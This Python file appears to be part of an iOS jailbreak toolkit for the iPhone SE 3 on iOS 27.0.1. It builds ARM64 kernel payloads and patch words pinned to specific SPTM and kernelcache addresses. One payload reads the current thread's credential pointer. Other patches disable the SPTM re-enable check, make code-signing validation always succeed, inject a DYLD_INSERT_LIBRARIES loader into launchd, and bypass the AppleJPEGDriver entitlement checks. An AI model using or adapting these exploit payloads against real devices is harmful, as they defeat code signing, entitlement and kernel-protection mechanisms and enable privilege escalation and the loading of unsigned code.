#!/usr/bin/env python3
"""
sptm_payload.py — ARM64 payload construction for the sptm_jb stage plan
(iPhone SE 3 / A15, iOS 27.0.1 build 24A446, SPTM-820.0.22).

Retargeted to 24A446: every SPTM-side address this payload family cares
about is pinned — address AND instruction word — against the on-disk
disassembly dumps (lab/old_sptm_retype.asm, lab/old_uat_init.asm), and
verify_24a_targets() re-checks every pin before anything ships, so a
different SPTM build cannot silently satisfy the target pins.

Stage B payload : verification stub — proves kernel-context execution by
                  writing the 'SPBY' magic to the scratch pointer (x0) and
                  returning it as the result.
Stage D patch   : NOP sled used to neutralise the SPTM re-enable call site.
Stage E patches : code-signing call-site return-success patch and the
                  launchd DYLD_INSERT_LIBRARIES env string that point
                  launchd at the tweak loader (see sptm_tweak.py).

The encoders below are deliberately tiny and explicit — every instruction
in a payload is generated from a named helper, never pasted as opaque hex.
Larger payloads (full SPTM-disable, shellcode chains) compose from the
same helpers.

Calling convention (staging stub -> payload):
    x0 = scratch address (stub-allocated kernel scratch page)
    x1 = payload context block (reserved for future stages)
Return:
    x0 = payload result word (read back by SPTM_PAYLOAD_EXEC)
"""

import os
import re
import struct

NOP = 0xD503201F          # arm64 NOP
RET = 0xD65F03C0          # arm64 RET (x30)

PAYLOAD_MAGIC = 0x53504259   # 'SPBY' — little-endian 'YBPS' in memory
ENV_VAR_NAME = "DYLD_INSERT_LIBRARIES"   # stage E launchd env variable name

# ---------------------------------------------------------------------------
# 24A446 target pins [O] — SPTM-820.0.22 (sptm.t8110.release)
# ---------------------------------------------------------------------------
# Every (address, instruction word) below is observed in the on-disk
# disassembly dumps lab/old_sptm_retype.asm / lab/old_uat_init.asm and is
# re-verified by verify_24a_targets(); the instruction word is part of the
# pin so a different SPTM build cannot silently satisfy the pins.

TARGET_BUILD = "24A446"     # iOS 27.0.1, SPTM-820.0.22, sptm.t8110.release
UAT_KNOB_OFFSET = 0x80      # uat->flag_0x80: "issue-gmmu-tlbis-at-retype"

class PinError(AssertionError):
    """A 24A446 target pin did not match the on-disk disassembly dumps."""

# (address, instruction word, asm dump, description)
_PINS = [
    (0x0270E8D9C, 0xD503237F, "old_sptm_retype.asm", "sptm_retype entry (pacibsp)"),
    (0x0270E8F9C, 0x3942012A, "old_sptm_retype.asm",
     "retype knob load: ldrb w10,[x9,#0x80]"),
    (0x0270E8FA0, 0x3600024A, "old_sptm_retype.asm",
     "retype knob gate: tbz w10,#0 -> skip GMMU drain"),
    (0x0270E8FA4, 0x92401EEA, "old_sptm_retype.asm",
     "GMMU drain block begin (and x10,x23,#0xff)"),
    (0x0270E8FE8, 0x7940C388, "old_sptm_retype.asm",
     "knob-on/knob-off merge point (ldrh w8,[x28,#0x60])"),
    (0x0270E9648, 0xD348356A, "old_sptm_retype.asm",
     "GMMU TLBI variant begin (ubfx x10,x11,#8,#6)"),
    (0x0270E96B0, 0x17FFFE4E, "old_sptm_retype.asm",
     "GMMU TLBI variant end (b -> merge point)"),
    (0x0270AF4D4, 0xD503237F, "old_uat_init.asm", "UAT init entry (pacibsp)"),
    (0x0270AF668, 0x52800008, "old_uat_init.asm",
     "UAT knob default: mov w8,#0 (absent property -> drain OFF)"),
    (0x0270AF674, 0x390202C8, "old_uat_init.asm",
     "UAT knob store: strb w8,[x22,#0x80]"),
]


def verify_24a_targets(asm_dir="lab", pins=None):
    """Re-check every 24A446 pin against the on-disk disassembly dumps.

    Returns the list of verified pins as (address, word, file, description)
    tuples. Raises PinError naming the offending pin on any mismatch or
    missing dump file.
    """
    asm_dir = os.path.abspath(asm_dir)
    for addr, word, fname, what in (pins if pins is not None else _PINS):
        path = os.path.join(asm_dir, fname)
        if not os.path.isfile(path):
            raise PinError(f"pin {addr:#011x} ({what}): dump not found: {path}")
        with open(path) as f:
            text = f.read()
        needle = f"fffffff{addr:09x}: "
        found = None
        for line in text.splitlines():
            if line.startswith(needle):
                found = line
                break
        if found is None:
            raise PinError(f"pin {addr:#011x} ({what}): address not present in {fname}")
        m = re.match(r"^[0-9a-f]{16}:\s+([0-9a-f]{8})\s", found)
        if m is None:
            raise PinError(f"pin {addr:#011x} ({what}): cannot parse dump line: {found!r}")
        if int(m.group(1), 16) != word:
            raise PinError(
                f"pin {addr:#011x} ({what}): instruction word mismatch — "
                f"expected {word:08x}, dump has {m.group(1)}"
            )
    return list(pins if pins is not None else _PINS)


def movz(rd: int, imm16: int, hw: int = 0, sf: bool = False) -> int:
    """MOVZ (wide immediate). sf=False -> 32-bit W register."""
    op = 0xD2800000 if sf else 0x52800000
    return op | ((hw & 0x3) << 21) | ((imm16 & 0xFFFF) << 5) | (rd & 0x1F)


def movk(rd: int, imm16: int, hw: int = 0, sf: bool = False) -> int:
    """MOVK (keep high bits, insert immediate)."""
    op = 0xF2800000 if sf else 0x72800000
    return op | ((hw & 0x3) << 21) | ((imm16 & 0xFFFF) << 5) | (rd & 0x1F)


def str_imm(rt: int, rn: int, imm: int = 0, size: int = 32) -> int:
    """STR (immediate, unsigned offset). size 32 or 64; imm must be size/8-aligned."""
    scale = size // 8
    op = 0xF9000000 if size == 64 else 0xB9000000
    return op | (((imm // scale) & 0xFFF) << 10) | ((rn & 0x1F) << 5) | (rt & 0x1F)


def ldr_imm(rt: int, rn: int, imm: int = 0, size: int = 64) -> int:
    """LDR (immediate, unsigned offset). size 32 or 64; imm must be size/8-aligned."""
    scale = size // 8
    op = 0xF9400000 if size == 64 else 0xB9400000
    return op | (((imm // scale) & 0xFFF) << 10) | ((rn & 0x1F) << 5) | (rt & 0x1F)


# MRS xN, TPIDR_EL1 encoding: 0xD538D080 | Rt
# Confirmed [O] at kauth_cred_get+0x0c (24A446 kernelcache).
MRS_TPIDR_EL1_X0 = 0xD538D080  # mrs x0, tpidr_el1 — OR with Rt for other registers

# Offsets confirmed [O] from kauth_cred_get (24A446 kernelcache):
#   kauth_cred_get: mrs x0,tpidr_el1; ldr x1,[x0,#0x410]; ldr x0,[x1,#0x8]; ret
THREAD_RO_OFFSET = 0x410   # thread_t -> thread_ro at [thread + 0x410]
TRO_CRED_OFFSET  = 0x8     # thread_ro -> tro_cred (ucred) at [thread_ro + 0x8]


def pack_insns(insns) -> bytes:
    """Pack a sequence of instruction words into little-endian bytes."""
    return b"".join(struct.pack("<I", i & 0xFFFFFFFF) for i in insns)


def build_verify_stub() -> bytes:
    """Stage B payload: MAGIC -> [x0], return MAGIC in x0.

        movz w0, #0x4259           ; low half of 'SPBY'
        movk w0, #0x5350, lsl #16  ; high half
        str  w0, [x0]              ; scratch pointer arrives in x0
        ret
    """
    magic = PAYLOAD_MAGIC
    return pack_insns([
        movz(0, magic & 0xFFFF),
        movk(0, (magic >> 16) & 0xFFFF, hw=1),
        str_imm(0, 0),
        RET,
    ])


def build_nop_patch(insns: int = 4) -> bytes:
    """Stage D patch body: `insns` NOPs — overwrites the SPTM re-enable
    call site so the check is never re-armed. Volatile by design; the
    staging stub re-applies it at boot."""
    return pack_insns([NOP] * insns)


def build_cs_return_success_patch() -> bytes:
    """Stage E patch body: `movz w0, #0 ; ret` — patches the code-signing
    page-validation call site so it returns KERN_SUCCESS immediately and
    unsigned tweak dylibs may load into platform binaries. Two
    instructions, no data: replace at most the call site, never more.
    """
    return pack_insns([movz(0, 0), RET])


def build_launchd_env_patch(loader_path: str) -> bytes:
    """Stage E patch body: the DYLD_INSERT_LIBRARIES environment string
    that points launchd at the tweak loader, NUL-terminated and padded to
    an 8-byte boundary so the kernel write primitive can emit it as
    64-bit words (stage E writes it into launchd's environment area).

    This is a data patch (the env string), not an instruction stream.
    """
    raw = (ENV_VAR_NAME + "=" + loader_path).encode() + b"\x00"
    while len(raw) % 8:
        raw += b"\x00"
    return raw


def build_stage_b_ucred_payload() -> bytes:
    """Stage B extended payload: writes MAGIC to scratch[0..4] AND ucred VA to
    scratch[8..16] via the tpidr_el1 → thread_ro → tro_cred chain.

    Entry: x0 = scratch_va = PAYLOAD_MAGIC (= 0x53504259).
    Return: x0 = scratch_va (still PAYLOAD_MAGIC, unchanged throughout).

        movz w1, #0x4259           ; w1 = magic lo
        movk w1, #0x5350, lsl#16   ; w1 = PAYLOAD_MAGIC
        str  w1, [x0, #0]          ; scratch[0..4] = magic  (x0 preserved)
        mrs  x1, tpidr_el1         ; x1 = current thread_t   [O] kauth_cred_get+0x0c
        ldr  x1, [x1, #0x410]     ; x1 = thread_ro            [O] thread→+0x410
        ldr  x1, [x1, #0x8]       ; x1 = tro_cred (ucred)     [O] thread_ro→+0x8
        str  x1, [x0, #8]         ; scratch[8..16] = ucred VA
        ret
    """
    magic = PAYLOAD_MAGIC
    return pack_insns([
        movz(1, magic & 0xFFFF),                        # movz w1, #0x4259
        movk(1, (magic >> 16) & 0xFFFF, hw=1),           # movk w1, #0x5350, lsl#16
        str_imm(1, 0, 0, 32),                             # str w1, [x0, #0]
        MRS_TPIDR_EL1_X0 | 1,                             # mrs x1, tpidr_el1
        ldr_imm(1, 1, THREAD_RO_OFFSET, 64),              # ldr x1, [x1, #0x410]
        ldr_imm(1, 1, TRO_CRED_OFFSET, 64),               # ldr x1, [x1, #0x8]
        str_imm(1, 0, 8, 64),                              # str x1, [x0, #8]
        RET,
    ])


def build_stage_b_payload() -> bytes:
    """Entry point used by sptm_jb.py stage B — returns the ucred-capturing variant."""
    return build_stage_b_ucred_payload()


# ---------------------------------------------------------------------------
# 24A446 kernelcache pins — AppleJPEGDriverUserClient.initWithTask ent bypass
# ---------------------------------------------------------------------------
# initWithTask VA: 0xfffffff008c7b0b4 (vtable slot 187, kernel-24A446.decompressed)
# The function caches two entitlement booleans at UC struct offsets +0x108/+0x109:
#   [uc+0x108] = bool(clientHasEntitlement("com.apple.applejpegdriver.poweron"))
#   [uc+0x109] = bool(clientHasEntitlement("com.apple.applejpegdriver.ajpegtestapp"))
# Both use identical pattern:
#   bl  clientHasEntitlement → x0 (task_t or NULL if absent)
#   cbz x0, <skip>          — skip strb entirely if no entitlement
#   ldr/ldr/cmp             — compare x0 with expected object
#   cset w8, eq             — w8 = 1 iff equal
#   strb w8, [x19, #off]   — cache result
# Patches applied via kwrite32 after stage C elevation (bypass SPTM write
# primitive). Original words verified against lab/kc/kernel-24A446.decompressed.

KC_BASE_VA = 0xfffffff007004000   # A15 24A446 KC slide-zero base (image base)

_MOV_W8_1 = 0x52800028            # movz w8, #1  (arm64 32-bit immediate move)

# (va, original_word [O], patch_word, description)
_JPEG_ENT_PINS = [
    (0xfffffff008c7b104, 0xb40001a0, NOP,       "poweron: cbz x0,skip → nop"),
    (0xfffffff008c7b114, 0x1a9f17e8, _MOV_W8_1, "poweron: cset w8,eq → mov w8,#1"),
    (0xfffffff008c7b148, 0xb40001a0, NOP,       "ajpegtestapp: cbz x0,skip → nop"),
    (0xfffffff008c7b158, 0x1a9f17e8, _MOV_W8_1, "ajpegtestapp: cset w8,eq → mov w8,#1"),
]


def verify_jpeg_ent_patches(kc_path=None):
    """Verify JPEG ent-bypass patch addresses against the KC binary.

    Returns (va, patch_word, description) list. Raises PinError on mismatch.
    """
    if kc_path is None:
        here = os.path.dirname(os.path.abspath(__file__))
        kc_path = os.path.join(here, "lab", "kc", "kernel-24A446.decompressed")
    if not os.path.isfile(kc_path):
        raise PinError(f"JPEG ent patch: KC not found: {kc_path}")
    kc_size = os.path.getsize(kc_path)
    result = []
    with open(kc_path, "rb") as f:
        for va, orig, patch, what in _JPEG_ENT_PINS:
            off = va - KC_BASE_VA
            if off < 0 or off + 4 > kc_size:
                raise PinError(f"JPEG ent pin {va:#x}: offset {off:#x} out of range")
            f.seek(off)
            found = struct.unpack("<I", f.read(4))[0]
            if found != orig:
                raise PinError(
                    f"JPEG ent pin {va:#x} ({what}): "
                    f"expected {orig:#010x}, found {found:#010x}")
            result.append((va, patch, what))
    return result


def build_jpeg_ent_patches(kc_path=None):
    """Return (kaddr, patch_word) pairs for JPEG entitlement bypass.

    Verifies KC binary pins first. Apply each via bypass.kwrite32(kaddr, word).
    """
    return [(va, pw) for va, pw, _ in verify_jpeg_ent_patches(kc_path)]


if __name__ == "__main__":
    import sys

    here = os.path.dirname(os.path.abspath(__file__))
    asm_dir = sys.argv[1] if len(sys.argv) > 1 else os.path.join(here, "lab")

    pins = verify_24a_targets(asm_dir)
    print(f"24A446 target pins verified: {len(pins)} "
          f"(build {TARGET_BUILD}, SPTM-820.0.22, sptm.t8110.release)")
    for addr, word, fname, what in pins:
        print(f"  {addr:09x}  {word:08x}  {fname}: {what}")

    print(f"\nstage B payload : {build_stage_b_payload().hex()}")
    print(f"stage D nop     : {build_nop_patch().hex()}")
    print(f"stage E cs patch: {build_cs_return_success_patch().hex()}")
    try:
        from sptm_tweak import LOADER_PATH
    except ImportError:
        LOADER_PATH = "/var/jb/usr/lib/sptm_loader.dylib"
    env = build_launchd_env_patch(LOADER_PATH)
    print(f"stage E env path: {env!r}")

    try:
        jpeg_patches = verify_jpeg_ent_patches()
        print(f"\nJPEG ent patches verified ({len(jpeg_patches)}):")
        for va, pw, what in jpeg_patches:
            print(f"  {va:#x}  patch={pw:#010x}  {what}")
    except PinError as e:
        print(f"\nJPEG ent patches: SKIP (KC not found or pin mismatch): {e}")
